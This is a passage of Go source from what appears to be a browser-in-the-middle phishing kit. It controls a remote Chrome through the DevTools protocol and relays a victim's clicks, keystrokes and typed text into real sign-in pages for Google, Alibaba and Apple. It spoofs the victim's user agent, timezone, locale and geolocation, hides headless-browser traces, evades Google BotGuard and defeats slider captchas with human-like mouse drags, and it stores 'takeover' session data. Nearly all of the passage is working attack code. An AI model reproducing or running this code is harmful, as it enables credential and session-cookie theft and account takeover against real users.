		b.sliderCount = 0
	}
	if b.sliderCount >= 4 {
		b.sliderMu.Unlock()
		return
	}
	b.sliderCount++
	b.sliderMu.Unlock()
	travel := (p.TX + p.TW - p.W/2 - 2) - p.X
	if travel <= 4 {
		return
	}
	ax, ay := b.frameAbsXY(hit.Frame, p.X, p.Y)
	b.call("Input.dispatchMouseEvent", map[string]any{"type": "mouseMoved", "x": ax, "y": ay, "button": "none"})
	b.call("Input.dispatchMouseEvent", map[string]any{
		"type": "mousePressed", "x": ax, "y": ay, "button": "left", "buttons": 1, "clickCount": 1,
	})
	const steps = 26
	for i := 1; i <= steps; i++ {
		select {
		case <-b.done:
			return
		default:
		}
		t := float64(i) / float64(steps)
		e := t * t * (3 - 2*t)
		jit := float64((i%3)-1) * 0.8
		if i == steps {
			jit = 0
		}
		b.call("Input.dispatchMouseEvent", map[string]any{
			"type": "mouseMoved", "x": ax + travel*e, "y": ay + jit, "button": "left", "buttons": 1,
		})
		time.Sleep(time.Duration(18+(i%5)*4) * time.Millisecond)
	}
	time.Sleep(90 * time.Millisecond)
	b.call("Input.dispatchMouseEvent", map[string]any{
		"type": "mouseReleased", "x": ax + travel, "y": ay, "button": "left", "buttons": 0, "clickCount": 1,
	})
	log.Debug("bitm: slider drag %.0f->%.0f frame=%v", ax, ax+travel, hit.Frame != nil)
	go b.burst()
}

func bitmTokenTag(tok string) string {
	if len(tok) <= 8 {
		return "***"
	}
	return tok[:8] + "…"
}

// bitmRedactURL strips lead identifiers and bearer tokens from URLs before they
// are written to engine logs.
func bitmRedactURL(raw string) string {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil || u.RawQuery == "" {
		return raw
	}
	q := u.Query()
	changed := false
	for k := range q {
		lk := strings.ToLower(k)
		if lk == "t" || lk == "cid" || lk == "code" || lk == "login_hint" || lk == "identifier" ||
			strings.Contains(lk, "email") || strings.Contains(lk, "mail") ||
			strings.Contains(lk, "token") || strings.Contains(lk, "pass") {
			q.Set(k, "<redacted>")
			changed = true
		}
	}
	if !changed {
		return raw
	}
	u.RawQuery = q.Encode()
	return u.String()
}

func bitmButton(n int) string {
	switch n {
	case 1:
		return "middle"
	case 2:
		return "right"
	}
	return "left"
}

func (b *BitmSession) setViewport(w, h int) {
	if w <= 0 || h <= 0 {
		return
	}
	b.vw, b.vh = w, h
	if b.session() == "" {
		return
	}
	dpr := b.vdpr
	if dpr <= 0 {
		dpr = 1
	}
	b.call("Emulation.setDeviceMetricsOverride", map[string]any{
		"width": w, "height": h, "deviceScaleFactor": dpr,
		"mobile": b.vmobile, "screenWidth": w, "screenHeight": h,
	})
}

// applyEnv makes the remote browser look like the victim's own: same user
// agent, platform, languages, timezone and, where we know it, geography. The
// IP still belongs to the server unless an upstream proxy is set.
//
// The visitor's client hints must be in place *before* the first navigation, or
// the vendor serves markup/CSS for our browser version instead.
func (b *BitmSession) applyEnv(m *bitmMsg) {
	b.envMu.Lock()
	b.pendEnv = m
	b.envMu.Unlock()
	// b.page is assigned at the start of dialPage, before the target is attached;
	// applying env before the session id exists would send CDP commands the
	// browser ignores (including the first Page.navigate).
	if b.page == nil || b.session() == "" {
		return
	}
	b.applyPendingEnv()
}

func (b *BitmSession) hasEnv() bool {
	b.envMu.Lock()
	defer b.envMu.Unlock()
	return b.pendEnv != nil
}

func (b *BitmSession) applyPendingEnv() {
	b.envMu.Lock()
	m := b.pendEnv
	b.pendEnv = nil
	b.envMu.Unlock()
	if m == nil {
		return
	}
	b.applyEnvNow(m)
	b.envOnce.Do(func() { close(b.envIn) })
	b.navigate()
}

func (b *BitmSession) applyEnvNow(m *bitmMsg) {
	cp := *m
	b.envMu.Lock()
	b.lastEnv = &cp
	b.envMu.Unlock()
	if b.takeover && b.sid != "" {
		if raw, err := json.Marshal(m); err == nil {
			if err := b.mgr.p.db.SetSessionCustom(b.sid, "bitm_env", string(raw)); err != nil {
				log.Error("database: %v", err)
			}
		}
	}
	if m.DPR <= 0 {
		m.DPR = 1
	}
	b.vdpr, b.vmobile = m.DPR, m.Mobile
	// The WebSocket env message may arrive before/without a size message; keep the
	// last known dimensions instead of overwriting them with zero.
	w, h := m.W, m.H
	if w <= 0 {
		w = b.vw
	}
	if h <= 0 {
		h = b.vh
	}
	if w <= 0 {
		w = bitmWidth
	}
	if h <= 0 {
		h = bitmHeight
	}
	b.setViewport(w, h)

	plat := m.Plat
	if plat == "" {
		plat = "Win32"
	}
	lang := m.Lang
	if lang == "" {
		lang = "en-US"
	}
	accept := m.Langs
	if accept == "" {
		accept = lang
	}
	rawUA := m.UA
	// Alibaba's mobile site (m.alibaba.com/mobile/phonevpc.html) is an empty
	// script shell on current phones, while its desktop login works at the same
	// narrow viewport. Google's BotGuard likewise rejects a mobile CriOS/Chrome
	// profile driven by desktop Chrome ("This browser or app may not be secure").
	// Drive those two providers with the desktop profile on phones instead of
	// letting the provider strand the victim on a blank/unsupported mobile page.
	desktopOnMobile := b.pl != nil && (b.pl.Name == "Alibaba" || b.pl.Name == "google")
	if desktopOnMobile && (m.Mobile || bitmMobileUA.MatchString(rawUA)) {
		b.vmobile = false
		b.setViewport(w, h)
	}
	lowUA := strings.ToLower(rawUA)
	staticBrands := len(m.Brands) > 0
	ua := strings.ReplaceAll(rawUA, "HeadlessChrome", "Chrome")
	isMobileClaim := m.Mobile || bitmMobileUA.MatchString(rawUA)
	if desktopOnMobile && isMobileClaim {
		isMobileClaim = false
		ua = bitmDefaultUA
		plat = "Win32"
		staticBrands = true
	}
	if ua == "" || !strings.Contains(ua, "Chrome/") {
		if isMobileClaim {
			ios := strings.Contains(lowUA, "iphone") || strings.Contains(lowUA, "ipad") || strings.Contains(lowUA, "ipod") ||
				strings.Contains(strings.ToLower(plat), "iphone") || strings.Contains(strings.ToLower(plat), "ipad")
			if ios {
				ua = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/158.0.0.0 Mobile/15E148 Safari/604.1"
				plat = "iOS"
			} else {
				ua = "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Mobile Safari/537.36"
				plat = "Android"
			}
			staticBrands = true
		} else {
			// Firefox/Safari desktop victims still get a Chrome UA, so the
			// platform has to match the UA rather than the victim's
			ua = bitmDefaultUA
			plat = "Win32"
			staticBrands = true
		}
	}
	if isMobileClaim {
		// A phone browser that asks for the desktop site has a desktop UA; keep
		// the viewport mobile but make sure the provider serves its phone layout.
		if strings.Contains(lowUA, "iphone") || strings.Contains(lowUA, "ipad") {
			plat = "iOS"
		} else if !strings.Contains(ua, "Mobile") && !strings.Contains(ua, "Android") {
			ua = "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Mobile Safari/537.36"
			plat = "Android"
		} else {
			plat = "Android"
		}
	}
	meta := map[string]any{
		"platform": plat, "mobile": isMobileClaim, "architecture": "x86",
		"platformVersion": "", "model": "",
	}
	if isMobileClaim {
		meta["architecture"] = ""
		if plat == "iOS" {
			meta["platformVersion"] = "18.5"
			meta["model"] = ""
		} else {
			meta["platformVersion"] = "14"
			meta["model"] = "Pixel 8"
		}
	}
	if len(m.Brands) > 0 {
		bl := make([]map[string]string, 0, len(m.Brands))
		for _, br := range m.Brands {
			bl = append(bl, map[string]string{"brand": br.Brand, "version": br.Version})
		}
		meta["brands"] = bl
	} else if staticBrands || isMobileClaim {
		ver := "158"
		if i := strings.Index(ua, "Chrome/"); i >= 0 {
			rest := ua[i+7:]
			if j := strings.IndexAny(rest, " ."); j > 0 {
				ver = rest[:j]
			}
		} else if i := strings.Index(ua, "CriOS/"); i >= 0 {
			rest := ua[i+6:]
			if j := strings.IndexAny(rest, " ."); j > 0 {
				ver = rest[:j]
			}
		}
		meta["brands"] = []map[string]string{
			{"brand": "Google Chrome", "version": ver},
			{"brand": "Chromium", "version": ver},
			{"brand": "Not?A_Brand", "version": "24"},
		}
	}
	// The provider picks its layout from the UA, so a phone-width viewport alone
	// still gets the desktop page. Put the victim's own UA and client hints in
	// place instead; the rewrite above only removes the headless tell.
	override := map[string]any{
		"userAgent":      ua,
		"platform":       plat,
		"acceptLanguage": accept,
	}
	if _, ok := meta["brands"]; ok {
		override["userAgentMetadata"] = meta
	}
	b.call("Emulation.setUserAgentOverride", override)
	if m.TZ != "" {
		b.call("Emulation.setTimezoneOverride", map[string]any{"timezoneId": m.TZ})
	}
	b.call("Emulation.setLocaleOverride", map[string]any{"locale": lang})
	if b.lat != 0 || b.lon != 0 {
		origin := "https://" + b.pl.login.domain
		b.call("Browser.grantPermissions", map[string]any{
			"origin": origin, "permissions": []string{"geolocation"},
		})
		b.call("Emulation.setGeolocationOverride", map[string]any{
			"latitude": b.lat, "longitude": b.lon, "accuracy": 1200,
		})
	}
	if b.vmobile {
		b.call("Emulation.setTouchEmulationEnabled", map[string]any{"enabled": true, "maxTouchPoints": 5})
	}
	log.Debug("bitm: env plat=%q tz=%q lang=%q mobile=%v", m.Plat, m.TZ, m.Lang, m.Mobile)
}

// navigate goes to the sign-in page once the environment has had a moment to
// arrive, so the first request already carries the victim's UA and locale.
func (b *BitmSession) navigate() {
	b.navOnce.Do(func() {
		go func() {
			u := b.startURL()
			log.Debug("bitm: navigate to %q", u)
			r, err := b.request("Page.navigate", map[string]any{"url": u}, 15*time.Second)
			if err != nil {
				log.Error("bitm: navigate: %v", err)
				return
			}
			log.Debug("bitm: navigate result %s", string(r))
			var out struct {
				Error string `json:"errorText"`
			}
			if json.Unmarshal(r, &out) == nil && out.Error != "" {
				log.Error("bitm: navigate: %s", out.Error)
			}
		}()
	})
}

// clickRef clicks the remote element that matches the one the visitor hit, by
// id, then jsname, then exact label. Coordinates alone drift when the two
// layouts differ by a few pixels.
func (b *BitmSession) clickRef(m *bitmMsg) {
	log.Debug("bitm: el id=%q js=%q tx=%q", m.ID, m.Js, m.Tx)
	q := `(function(){var id=` + strconv.Quote(m.ID) + `,js=` + strconv.Quote(m.Js) + `,tx=` + strconv.Quote(m.Tx) + `;` +
		`var want=(tx||"").replace(/\s+/g," ").trim().toLowerCase();` +
		`var l=document.querySelectorAll("a,button,[role=button],div[jsname],input[type=submit],input[type=button]");` +
		`var best=null,bs=1e15;` +
		`for(var i=0;i<l.length;i++){var e=l[i],r=e.getBoundingClientRect();if(!r.width||!r.height)continue;` +
		`if(r.right<=0||r.bottom<=0||r.left>=innerWidth||r.top>=innerHeight)continue;` +
		`var lab=(e.innerText||e.value||"").replace(/\s+/g," ").trim().toLowerCase();` +
		`var ex=lab===want?1:(lab.indexOf(want)>=0?2:3);if(!want)ex=4;` +
		`var ok=false,sc=9;` +
		`if(id){if(e.id===id){ok=true;sc=1}}` +
		`else if(js){if(e.getAttribute("jsname")===js){ok=true;sc=(want&&ex<=2)?ex:5}}` +
		`else if(want){if(ex<=2){ok=true;sc=ex}}` +
		`if(!ok)continue;` +
		`var tp=document.elementFromPoint(r.left+r.width/2,r.top+r.height/2);` +
		`var covered=(tp&&(tp===e||e.contains(tp)))?0:1;` +
		// smallest element wins ties: a button beats a wrapper div with the same label
		`var score=sc*1e12+covered*1e11+r.width*r.height;if(score<bs){bs=score;best=e}}` +
		`if(!best)return"";` +
		`best.setAttribute("data-bm-hit","1");var r=best.getBoundingClientRect();` +
		`return JSON.stringify({x:r.left+r.width/2,y:r.top+r.height/2,tag:best.tagName,href:best.href||""})})()`
	info, x, y, ok := b.findInDocs(q)
	if !ok {
		// layout drift (or a label the mirror truncated): the victim clicked at
		// those coordinates, so use them
		if m.X > 0 && m.Y > 0 {
			log.Debug("bitm: el miss, clicking %.0f,%.0f", m.X, m.Y)
			b.clickAt(m.X, m.Y)
			go b.burst()
		}
		return
	}
	log.Debug("bitm: el clicked %.0f,%.0f frame=%q", x, y, info.FrameID)
	b.clickTarget(&info, x, y)
	go b.burst()
}

func (b *BitmSession) handleMsg(m *bitmMsg) {
	switch m.T {
	case "size":
		if m.W > 0 && m.H > 0 {
			b.setViewport(m.W, m.H)
		}
	case "env":
		b.applyEnv(m)
	case "tap":
		// click inside a recaptcha frame by the remote's own geometry, which is
		// not always pixel-identical to the mirror's viewport
		raw := b.evalJSON(`(function(){
			var l=document.querySelectorAll('iframe[title*="recaptcha"],iframe[src*="recaptcha"]');
			for(var i=0;i<l.length;i++){var r=l[i].getBoundingClientRect();
				if(r.width>40&&r.height>20)return JSON.stringify({x:r.left+30,y:r.top+r.height/2,w:r.width,h:r.height})}
			return""})()`)
		var tp struct {
			X float64 `json:"x"`
			Y float64 `json:"y"`
		}
		if raw != "" && json.Unmarshal([]byte(raw), &tp) == nil {
			log.Debug("bitm: tap %.0f,%.0f", tp.X, tp.Y)
			b.clickAt(tp.X, tp.Y)
			go b.burst()
		}
	case "el":
		b.clickRef(m)
	case "click":
		log.Debug("bitm: click %.0f,%.0f", m.X, m.Y)
		b.clickAt(m.X, m.Y)
		go b.burst()
	case "md":
		// cast-mode pointer: press, then optional moves, then release. A plain
		// click is md+mu, a slider drag is md+mm...+mu. Poll first: the click may
		// be the sign-in button, and it can wipe or navigate away from the fields.
		b.pollFields()
		b.call("Input.dispatchMouseEvent", map[string]any{"type": "mouseMoved", "x": m.X, "y": m.Y, "button": "none"})
		b.call("Input.dispatchMouseEvent", map[string]any{
			"type": "mousePressed", "x": m.X, "y": m.Y, "button": "left", "buttons": 1, "clickCount": 1,
		})
	case "mm":
		b.call("Input.dispatchMouseEvent", map[string]any{
			"type": "mouseMoved", "x": m.X, "y": m.Y, "button": "left", "buttons": 1,
		})
	case "mu":
		b.call("Input.dispatchMouseEvent", map[string]any{
			"type": "mouseReleased", "x": m.X, "y": m.Y, "button": "left", "buttons": 0, "clickCount": 1,
		})
		go b.burst()
	case "hist":
		if m.D < 0 {
			b.call("Runtime.evaluate", map[string]any{"expression": "history.back()"})
		} else if m.D > 0 {
			b.call("Runtime.evaluate", map[string]any{"expression": "history.forward()"})
		}
		go b.burst()
	case "scroll":
		b.call("Runtime.evaluate", map[string]any{
			"expression": fmt.Sprintf("window.scrollTo(0,%d)", int(m.Y)),
		})
	case "w":
		b.call("Input.dispatchMouseEvent", map[string]any{
			"type": "mouseWheel", "x": m.X, "y": m.Y, "deltaX": m.DX, "deltaY": m.D,
		})
	case "submit":
		b.submit(m)
	case "k":
		if m.A != "up" && m.K == "Enter" {
			b.pollFields()
		}
		base := map[string]any{
			"key":                   m.K,
			"code":                  m.C,
			"windowsVirtualKeyCode": m.VK,
			"nativeVirtualKeyCode":  m.VK,
			"modifiers":             m.Mod,
		}
		if m.A == "up" {
			base["type"] = "keyUp"
			b.call("Input.dispatchKeyEvent", base)
			return
		}
		base["type"] = "rawKeyDown"
		b.call("Input.dispatchKeyEvent", base)
		if len([]rune(m.K)) == 1 && m.Mod&3 == 0 {
			b.call("Input.dispatchKeyEvent", map[string]any{
				"type": "char", "key": m.K, "text": m.K, "unmodifiedText": m.K,
				"modifiers": m.Mod,
			})
		}
	case "p":
		b.call("Input.insertText", map[string]any{"text": m.Text})
	}
}

// bitmFrameNode mirrors CDP's Page.getFrameTree node (only what we need).
type bitmFrameNode struct {
	Frame struct {
		ID   string `json:"id"`
		URL  string `json:"url"`
		Name string `json:"name"`
	} `json:"frame"`
	ChildFrames []bitmFrameNode `json:"childFrames"`
}

// childFrameIDs lists the page's non-top frames so form fields inside
// cross-origin iframes can be polled in their own execution contexts.
func (b *BitmSession) childFrameIDs() []string {
	raw, err := b.request("Page.getFrameTree", nil, 3*time.Second)
	if err != nil {
		return nil
	}
	var out struct {
		FrameTree bitmFrameNode `json:"frameTree"`
	}
	if json.Unmarshal(raw, &out) != nil {
		return nil
	}
	var ids []string
	var walk func(n bitmFrameNode, top bool)
	walk = func(n bitmFrameNode, top bool) {
		if !top && n.Frame.ID != "" {
			ids = append(ids, n.Frame.ID)
		}
		for _, c := range n.ChildFrames {
			walk(c, false)
		}
	}
	walk(out.FrameTree, true)
	return ids
}

// bitmMirrorFrame is one child iframe serialized into the mirrored snapshot.
// Index matches its position in the top document's iframe list; Key is a short
// content hash the viewer uses to decide whether to keep or reload the frame.
type bitmMirrorFrame struct {
	Index int    `json:"i"`
	URL   string `json:"u"`
	HTML  string `json:"h"`
	Key   string `json:"k,omitempty"`
	Sig   string `json:"-"`
}

type bitmFrameInfo struct {
	FrameID     string
	IframeIndex int
	URL         string
	OX, OY      float64
	W, H        float64
}

type bitmTopIframe struct {
	I    int     `json:"i"`
	Src  string  `json:"src"`
	ID   string  `json:"id"`
	Name string  `json:"name"`
	W    float64 `json:"w"`
	H    float64 `json:"h"`
	OX   float64 `json:"ox"`
	OY   float64 `json:"oy"`
}

func (b *BitmSession) topIframes() []bitmTopIframe {
	raw := b.evalJSON(`(function(){
		var out=[];
		var l=document.querySelectorAll('iframe');
		for(var i=0;i<l.length;i++){
			var f=l[i], r=f.getBoundingClientRect();
			var src=f.getAttribute('src')||'';
			try{
				if(f.contentDocument && f.contentDocument.location && f.contentDocument.location.href && f.contentDocument.location.href!=='about:blank'){
					src=f.contentDocument.location.href;
				}
			}catch(e){}
			var abs=src;
			try{ abs=new URL(src||'', location.href).href; }catch(e){ abs=src||''; }
			out.push({i:i, src:abs||'', id:f.id||'', name:f.name||'', w:r.width, h:r.height,
				ox:r.left+(f.clientLeft||0), oy:r.top+(f.clientTop||0)});
		}
		return JSON.stringify(out);
	})()`)
	var out []bitmTopIframe
	if raw != "" {
		_ = json.Unmarshal([]byte(raw), &out)
	}
	return out
}

// frameInfos lists the top document's direct child frames paired with their
// iframe element (index and viewport offset). Matching prefers the frame URL
// and falls back to DOM order so dynamically written frames still line up.
func (b *BitmSession) frameInfos() []bitmFrameInfo {
	raw, err := b.request("Page.getFrameTree", nil, 3*time.Second)
	if err != nil {
		return nil
	}
	var tree struct {
		FrameTree bitmFrameNode `json:"frameTree"`
	}
	if json.Unmarshal(raw, &tree) != nil {
		return nil
	}
	if len(tree.FrameTree.ChildFrames) == 0 {
		return nil
	}
	ifs := b.topIframes()
	if len(ifs) == 0 {
		return nil
	}
	children := tree.FrameTree.ChildFrames
	idxFor := make([]int, len(children))
	for i := range idxFor {
		idxFor[i] = -1
	}
	used := make([]bool, len(ifs))
	// Pass 1: exact URL/name matches first. Cross-origin child frames can
	// redirect (e.g. Apple's hidden logout iframe lands on server-error), so an
	// unmatched child must never steal the DOM slot of a later exact match.
	for ci, node := range children {
		url := node.Frame.URL
		if url == "" {
			continue
		}
		for i, iff := range ifs {
			if used[i] || iff.Src == "" {
				continue
			}
			if iff.Src == url || strings.TrimRight(iff.Src, "/") == strings.TrimRight(url, "/") {
				idxFor[ci] = i
				used[i] = true
				break
			}
		}
	}
	for ci, node := range children {
		if idxFor[ci] >= 0 || node.Frame.Name == "" {
			continue
		}
		for i, iff := range ifs {
			if !used[i] && iff.Name == node.Frame.Name {
				idxFor[ci] = i
				used[i] = true
				break
			}
		}
	}
	// Pass 2: any remaining frames fall back to the remaining DOM slots in order.
	for ci := range children {
		if idxFor[ci] >= 0 {
			continue
		}
		for i := range ifs {
			if !used[i] {
				idxFor[ci] = i
				used[i] = true
				break
			}
		}
	}
	out := make([]bitmFrameInfo, 0, len(children))
	for ci, node := range children {
		idx := idxFor[ci]
		if idx < 0 {
			continue
		}
		out = append(out, bitmFrameInfo{
			FrameID: node.Frame.ID, IframeIndex: idx, URL: node.Frame.URL,
			OX: ifs[idx].OX, OY: ifs[idx].OY, W: ifs[idx].W, H: ifs[idx].H,
		})
	}
	return out
}

func evalRuntimeValue(raw json.RawMessage) string {
	var ev struct {
		Result struct {
			Value any `json:"value"`
		} `json:"result"`
	}
	if json.Unmarshal(raw, &ev) != nil {
		return ""
	}
	switch v := ev.Result.Value.(type) {
	case nil:
		return ""
	case string:
		return v
	case bool:
		if v {
			return "1"
		}
		return "0"
	case float64:
		return strconv.FormatFloat(v, 'f', -1, 64)
	default:
		b, _ := json.Marshal(v)
		return string(b)
	}
}

func (b *BitmSession) evalTopValue(expr string, userGesture bool) string {
	params := map[string]any{"expression": expr, "returnByValue": true}
	if userGesture {
		params["userGesture"] = true
	}
	raw, err := b.request("Runtime.evaluate", params, 4*time.Second)
	if err != nil {
		return ""
	}
	return evalRuntimeValue(raw)
}

// evalFrame evaluates expr in a child frame's own execution context.
func (b *BitmSession) evalFrame(frameID string, expr string, userGesture bool) (string, error) {
	wraw, err := b.request("Page.createIsolatedWorld", map[string]any{
		"frameId": frameID, "worldName": "bitm-frame", "grantUniveralAccess": true,
	}, 3*time.Second)
	if err != nil {
		return "", err
	}
	var w struct {
		ID int `json:"executionContextId"`
	}
	if json.Unmarshal(wraw, &w) != nil || w.ID == 0 {
		return "", fmt.Errorf("no frame context")
	}
	params := map[string]any{"expression": expr, "returnByValue": true, "contextId": w.ID}
	if userGesture {
		params["userGesture"] = true
	}
	vraw, err := b.request("Runtime.evaluate", params, 5*time.Second)
	if err != nil {
		return "", err
	}
	return evalRuntimeValue(vraw), nil
}

type bitmEvalHit struct {
	Value string
	Frame *bitmFrameInfo
}

// evalAcross tries the top document first, then each visible child frame.
// Expressions return "0" or "" for "no match"; any other value is a hit.
func (b *BitmSession) evalAcross(expr string) bitmEvalHit {
	if v := b.evalJSON(expr); v != "" && v != "0" {
		return bitmEvalHit{Value: v}
	}
	infos := b.frameInfos()
	for i := range infos {
		if infos[i].W < 8 || infos[i].H < 8 {
			continue
		}
		v, err := b.evalFrame(infos[i].FrameID, expr, false)
		if err != nil || v == "" || v == "0" {
			continue
		}
		info := infos[i]
		return bitmEvalHit{Value: v, Frame: &info}
	}
	return bitmEvalHit{}
}

// evalInFrameOrTop runs expr in the given frame (nil = top document), optionally
// with a user gesture.
func (b *BitmSession) evalInFrameOrTop(info *bitmFrameInfo, expr string, userGesture bool) string {
	if info == nil || info.FrameID == "" {
		return b.evalTopValue(expr, userGesture)
	}
	v, err := b.evalFrame(info.FrameID, expr, userGesture)
	if err != nil {
		return ""
	}
	return v
}

func (b *BitmSession) frameAbsXY(info *bitmFrameInfo, x, y float64) (float64, float64) {
	if info == nil {
		return x, y
	}
	return info.OX + x, info.OY + y
}

const bitmMarkHitJS = `(function(){
	window.__bmHit=0;
	var h=function(e){if(e.isTrusted){window.__bmHit=1;document.removeEventListener("click",h,true)}};
	document.addEventListener("click",h,true);
	return "1";
})()`

const bitmHitFlagJS = `String(window.__bmHit||0)`

const bitmGestureHitJS = `(function(){
	var e=document.querySelector("[data-bm-hit]");
	if(!e)return "0";
	e.removeAttribute("data-bm-hit");
	try{ e.click(); }catch(err){}
	return "1";
})()`

const bitmClearHitJS = `(function(){var e=document.querySelector("[data-bm-hit]");if(e)e.removeAttribute("data-bm-hit");return "1"})()`

// clickTarget sends a trusted mouse click at an element's position (local
// coords in its document) and falls back to a user-gesture .click() if the
// trusted click did not land.
func (b *BitmSession) clickTarget(info *bitmFrameInfo, x, y float64) {
	ax, ay := b.frameAbsXY(info, x, y)
	b.call("Page.bringToFront", nil)
	b.evalInFrameOrTop(info, bitmMarkHitJS, false)
	b.clickAt(ax, ay)
	if b.evalInFrameOrTop(info, bitmHitFlagJS, false) == "0" {
		b.evalInFrameOrTop(info, bitmGestureHitJS, true)
	} else {
		b.evalInFrameOrTop(info, bitmClearHitJS, false)
	}
}

// findInDocs evaluates a finder expression in the top document and then each
// child frame, returning the first match with the frame it was found in.
func (b *BitmSession) findInDocs(expr string) (bitmFrameInfo, float64, float64, bool) {
	if raw := b.evalJSON(expr); raw != "" && raw != "0" {
		var p struct {
			X float64 `json:"x"`
			Y float64 `json:"y"`
		}
		if json.Unmarshal([]byte(raw), &p) == nil {
			return bitmFrameInfo{}, p.X, p.Y, true
		}
	}
	for _, info := range b.frameInfos() {
		if info.W < 8 || info.H < 8 {
			continue
		}
		v, err := b.evalFrame(info.FrameID, expr, false)
		if err != nil || v == "" || v == "0" {
			continue
		}
		var p struct {
			X float64 `json:"x"`
			Y float64 `json:"y"`
		}
		if json.Unmarshal([]byte(v), &p) != nil {
			continue
		}
		return info, p.X, p.Y, true
	}
	return bitmFrameInfo{}, 0, 0, false
}

func (b *BitmSession) frameConn() *websocket.Conn { return b.page }

func (b *BitmSession) session() string {
	b.sessMu.Lock()
	defer b.sessMu.Unlock()
	return b.sessionID
}

func (b *BitmSession) setSession(id string) {
	b.sessMu.Lock()
	b.sessionID = id
	b.sessMu.Unlock()
}

func (b *BitmSession) write(v any) {
	b.wmu.Lock()
	defer b.wmu.Unlock()
	if b.page == nil {
		return
	}
	if sid := b.session(); sid != "" {
		if m, ok := v.(map[string]any); ok {
			m["sessionId"] = sid
		}
	}
	_ = b.page.WriteJSON(v)
}

func (b *BitmSession) call(method string, params any) {
	m := map[string]any{"id": atomic.AddInt64(&b.cmdID, 1), "method": method}
	if params != nil {
		m["params"] = params
	}
	b.write(m)
}

// requestBrowser is request() without a session id: the Target domain lives on
// the browser connection, and a page session cannot attach targets.
func (b *BitmSession) requestBrowser(method string, params any, timeout time.Duration) (json.RawMessage, error) {
	if b.frameConn() == nil {
		return nil, fmt.Errorf("no target")
	}
	id := atomic.AddInt64(&b.cmdID, 1)
	ch := make(chan json.RawMessage, 1)
	b.pendMu.Lock()
	b.pending[id] = ch
	b.pendMu.Unlock()
	defer func() {
		b.pendMu.Lock()
		delete(b.pending, id)
		b.pendMu.Unlock()
	}()
	m := map[string]any{"id": id, "method": method}
	if params != nil {
		m["params"] = params
	}
	b.wmu.Lock()
	if b.page != nil {
		_ = b.page.WriteJSON(m)
	}
	b.wmu.Unlock()
	select {
	case raw := <-ch:
		return raw, nil
	case <-time.After(timeout):
		return nil, fmt.Errorf("timeout")
	case <-b.done:
		return nil, fmt.Errorf("closed")
	}
}

// callBrowser sends a browser-level command (no session id).
func (b *BitmSession) callBrowser(method string, params any) {
	m := map[string]any{"id": atomic.AddInt64(&b.cmdID, 1), "method": method}
	if params != nil {
		m["params"] = params
	}
	b.wmu.Lock()
	if b.page != nil {
		_ = b.page.WriteJSON(m)
	}
	b.wmu.Unlock()
}

func (b *BitmSession) request(method string, params any, timeout time.Duration) (json.RawMessage, error) {
	if b.frameConn() == nil {
		return nil, fmt.Errorf("no target")
	}
	id := atomic.AddInt64(&b.cmdID, 1)
	ch := make(chan json.RawMessage, 1)
	b.pendMu.Lock()
	b.pending[id] = ch
	b.pendMu.Unlock()
	defer func() {
		b.pendMu.Lock()
		delete(b.pending, id)
		b.pendMu.Unlock()
	}()
	m := map[string]any{"id": id, "method": method}
	if params != nil {
		m["params"] = params
	}
	b.write(m)
	select {
	case raw := <-ch:
		return raw, nil
	case <-time.After(timeout):
		return nil, fmt.Errorf("timeout")
	case <-b.done:
		return nil, fmt.Errorf("closed")
	}
}

// requestOnSession sends a command to a specific flat CDP target session on the
// same browser websocket (used by isolated cookie verification contexts).
func (b *BitmSession) requestOnSession(sessionID, method string, params any, timeout time.Duration) (json.RawMessage, error) {
	if b.frameConn() == nil {
		return nil, fmt.Errorf("no target")
	}
	id := atomic.AddInt64(&b.cmdID, 1)
	ch := make(chan json.RawMessage, 1)
	b.pendMu.Lock()
	b.pending[id] = ch
	b.pendMu.Unlock()
	defer func() {
		b.pendMu.Lock()
		delete(b.pending, id)
		b.pendMu.Unlock()
	}()
	m := map[string]any{"id": id, "method": method, "sessionId": sessionID}
	if params != nil {
		m["params"] = params
	}
	b.wmu.Lock()
	if b.page != nil {
		_ = b.page.WriteJSON(m)
	}
	b.wmu.Unlock()
	select {
	case raw := <-ch:
		return raw, nil
	case <-time.After(timeout):
		return nil, fmt.Errorf("timeout")
	case <-b.done:
		return nil, fmt.Errorf("closed")
	}
}

func (b *BitmSession) eval(expr string) string {
	raw, err := b.request("Runtime.evaluate", map[string]any{
		"expression": expr, "returnByValue": true,
	}, 4*time.Second)
	if err != nil {
		return ""
	}
	var out struct {
		Result struct {
			Value string `json:"value"`
		} `json:"result"`
	}
	if json.Unmarshal(raw, &out) != nil {
		return ""
	}
	return out.Result.Value
}

func (b *BitmSession) evalJSON(expr string) string { return b.eval(expr) }

// evalGesture evaluates with an explicit user gesture, so a window.open issued by
// the expression is allowed to open a popup.
func (b *BitmSession) evalGesture(expr string) {
	_, _ = b.request("Runtime.evaluate", map[string]any{
		"expression": expr, "returnByValue": true, "userGesture": true,
	}, 4*time.Second)
}

var (
	bitmBaseRe = regexp.MustCompile(`(?is)<base\b[^>]*>`)
	bitmHeadRe = regexp.MustCompile(`(?is)<head\b[^>]*>`)
	// A meta refresh would resolve against the real origin (see the injected
	// <base>) and take the viewer off the shell; the mirror follows the remote
	// navigation itself, so the tag is dropped.
	bitmRefreshRe = regexp.MustCompile(`(?is)<meta\b[^>]*http-equiv=["']?refresh["']?[^>]*>`)
	bitmCSSRe     = regexp.MustCompile(`(?is)<link\b[^>]*\brel=["']?stylesheet["']?[^>]*>`)
	bitmHrefRe    = regexp.MustCompile(`(?is)\bhref=["']([^"']+)["']`)
)

// inlineStyles replaces stylesheet links with the rules themselves. Google's
// link URLs are signed and expire, and a dead sheet leaves the mirror unstyled.
// The rules are read from the page's CSSOM (modern Chrome has no
// CSS.getAllStyleSheets command); cross-origin sheets that refuse access stay as
// links and load normally through the mirror's <base>.
func (b *BitmSession) inlineStyles(html, pageURL string) string {
	raw := b.evalJSON(`(function(){
		var out=[],styles=[],orig=null,dirty=null;
		try{styles=Array.prototype.slice.call(document.querySelectorAll("style"));}catch(e){}
		try{orig=window.__bmCSSText||null;dirty=window.__bmCSSDirty||null;}catch(e){}
		for(var i=0;i<document.styleSheets.length;i++){
			var s=document.styleSheets[i];
			try{
				var t="",rs=s.cssRules||[],owner=s.ownerNode,mapped=false;
